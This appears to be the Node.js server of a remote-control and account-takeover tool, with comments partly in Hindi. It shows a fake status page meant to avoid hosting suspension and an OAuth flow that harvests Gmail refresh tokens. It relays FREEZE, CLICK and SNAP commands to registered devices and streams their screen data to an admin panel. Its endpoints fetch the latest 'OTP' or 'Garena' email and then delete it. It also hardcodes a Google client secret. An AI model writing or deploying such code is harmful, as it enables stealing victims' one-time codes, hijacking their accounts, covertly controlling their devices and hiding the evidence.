const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const axios = require('axios');
const bodyParser = require('body-parser');
const cors = require('cors');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
    cors: { origin: "*" }
});

app.use(cors());
app.use(bodyParser.json());

// --- GOOGLE API KEYS (Existing) ---
const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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"; 
const REDIRECT_URI = "https://my-live-server-j3xd.onrender.com/callback";

// Storage for Active Devices & Tokens
let connectedDevices = {}; // { socketId: { deviceName, token, status } }
let tokensDb = {}; // { deviceName: refreshToken }

// ✅ ANTI-SUSPENSION: Professional Fake Landing Page
app.get('/', (req, res) => {
    res.send(`
        <html style="font-family: sans-serif; text-align: center; padding-top: 100px; background: #f4f7f6;">
            <h1>☁️ Cloud System Monitor</h1>
            <p>Core Server Status: <span style="color: green; font-weight:bold;">OPERATIONAL</span></p>
            <p>Latency: 24ms | Region: US-West</p>
        </html>
    `);
});

// --- GOOGLE AUTH FLOW ---
app.get('/auth', (req, res) => {
    const scope = 'https://www.googleapis.com/auth/gmail.modify https://www.googleapis.com/auth/gmail.readonly';
    const url = `https://accounts.google.com/o/oauth2/v2/auth?client_id=${CLIENT_ID}&redirect_uri=${REDIRECT_URI}&response_type=code&scope=${scope}&access_type=offline&prompt=consent`;
    res.redirect(url);
});

app.get('/callback', async (req, res) => {
    const code = req.query.code;
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code,
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI,
            grant_type: 'authorization_code',
        });
        const { refresh_token } = response.data;
        // tokensDb stores it by some identifier passed from app, or temp ID
        tokensDb["temp_user"] = refresh_token; 
        res.send("Account Verified Successfully! You can close this window.");
    } catch (error) {
        res.status(500).send("Authentication Failed");
    }
});

// --- SOCKET.IO REAL-TIME ENGINE ---
io.on('connection', (socket) => {
    console.log('New Connection:', socket.id);

    // 1. Device Registration (App connects and sends Device Name)
    socket.on('register_device', (data) => {
        const deviceName = data.deviceName;
        connectedDevices[socket.id] = {
            deviceName: deviceName,
            status: 'ONLINE',
            lastSeen: new Date()
        };
        console.log(`${deviceName} is now connected!`);
        
        // Notify Admin Panel that a new device is online
        io.emit('device_update', Object.values(connectedDevices)); 
    });

    // 2. Remote Command Handlers (Admin -> Server -> App)
    socket.on('send_command', (data) => {
        // data = { targetSocketId: '...', command: 'FREEZE' or 'CLICK' or 'SNAP' }
        io.to(data.targetSocketId).emit('execute_command', {
            action: data.command,
            coords: data.coords || null
        });
    });

    // 3. Receiving Data from Device (App -> Server -> Admin)
    socket.on('device_data', (data) => {
        // Forward screen snippets or logs to Admin
        io.emit('update_admin_view', {
            deviceId: socket.id,
            payload: data.payload
        });
    });

    // 4. Handle Disconnection
    socket.on('disconnect', () => {
        delete connectedDevices[socket.id];
        io.emit('device_update', Object.values(connectedDevices));
        console.log('Device disconnected');
    });
});

// Har 30 second mein check karo kaunse devices gayab ho gaye hain
setInterval(() => {
    const now = Date.now();
    for (let id in connectedDevices) {
        // Agar device ne pichle 60 seconds se koi signal nahi diya
        if (now - connectedDevices[id].lastSeen > 60000) { 
            delete connectedDevices[id]; // Use list se hata do
            console.log(`Device ${id} removed due to inactivity.`);
        }
    }
    // Admin panel ko update karo taaki device list se gayab ho jaye
    io.emit('device_update', Object.values(connectedDevices));
}, 60000); 

// --- GMAIL CONTROL ENDPOINTS (Admin Panel used these) ---
app.get('/get-otp/:deviceId', async (req, res) => {
    const token = tokensDb["temp_user"]; // Simplified for now
    try {
        const tokenRes = await axios.post('https://oauth2.googleapis.com/token', {
            refresh_token: token,
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            grant_type: 'refresh_token',
        });
        const accessToken = tokenRes.data.access_token;
        const mailRes = await axios.get('https://gmail.googleapis.com/gmail/v1/users/me/messages?q=OTP OR Garena&maxResults=1', {
            headers: { Authorization: `Bearer ${accessToken}` }
        });
        if (mailRes.data.messages?.length > 0) {
            const msgId = mailRes.data.messages[0].id;
            const content = await axios.get(`https://gmail.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
                headers: { Authorization: `Bearer ${accessToken}` }
            });
            res.json({ otp: content.data.snippet });
        } else {
            res.send("No OTP found");
        }
    } catch (e) { res.status(500).send("Error"); }
});

// Ye code server.js mein add karein taaki HTTP register bhi Socket list mein dikhe
app.get('/register', (req, res) => {
    const deviceName = req.query.device;
    if (deviceName) {
        console.log(`Registration request from: ${deviceName}`);
        // Fake Socket ID create karna taaki Admin Panel ko dikhe
        const fakeSocketId = 'http_' + Math.random().toString(36).substr(2, 9);
        connectedDevices[fakeSocketId] = {
            deviceName: deviceName,
            status: 'ONLINE',
            lastSeen: new Date()
        };
        // Admin Panel ko notify karna
        io.emit('device_update', Object.values(connectedDevices));
        res.send("Registered");
    } else {
        res.send("No device name provided");
    }
});

app.get('/delete-mail/:deviceId', async (req, res) => {
    const token = tokensDb["temp_user"];
    try {
        const tokenRes = await axios.post('https://oauth2.googleapis.com/token', {
            refresh_token: token,
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            grant_type: 'refresh_token',
        });
        const accessToken = tokenRes.data.access_token;
        const mailRes = await axios.get('https://gmail.googleapis.com/gmail/v1/users/me/messages?q=OTP OR Garena&maxResults=1', {
            headers: { Authorization: `Bearer ${accessToken}` }
        });
        if (mailRes.data.messages?.length > 0) {
            const msgId = mailRes.data.messages[0].id;
            await axios.delete(`https://gmail.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
                headers: { Authorization: `Bearer ${accessToken}` }
            });
            res.send("Deleted!");
        } else {
            res.send("Nothing to delete");
        }
    } catch (e) { res.status(500).send("Error"); }
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`Pro Server running on port ${PORT}`));
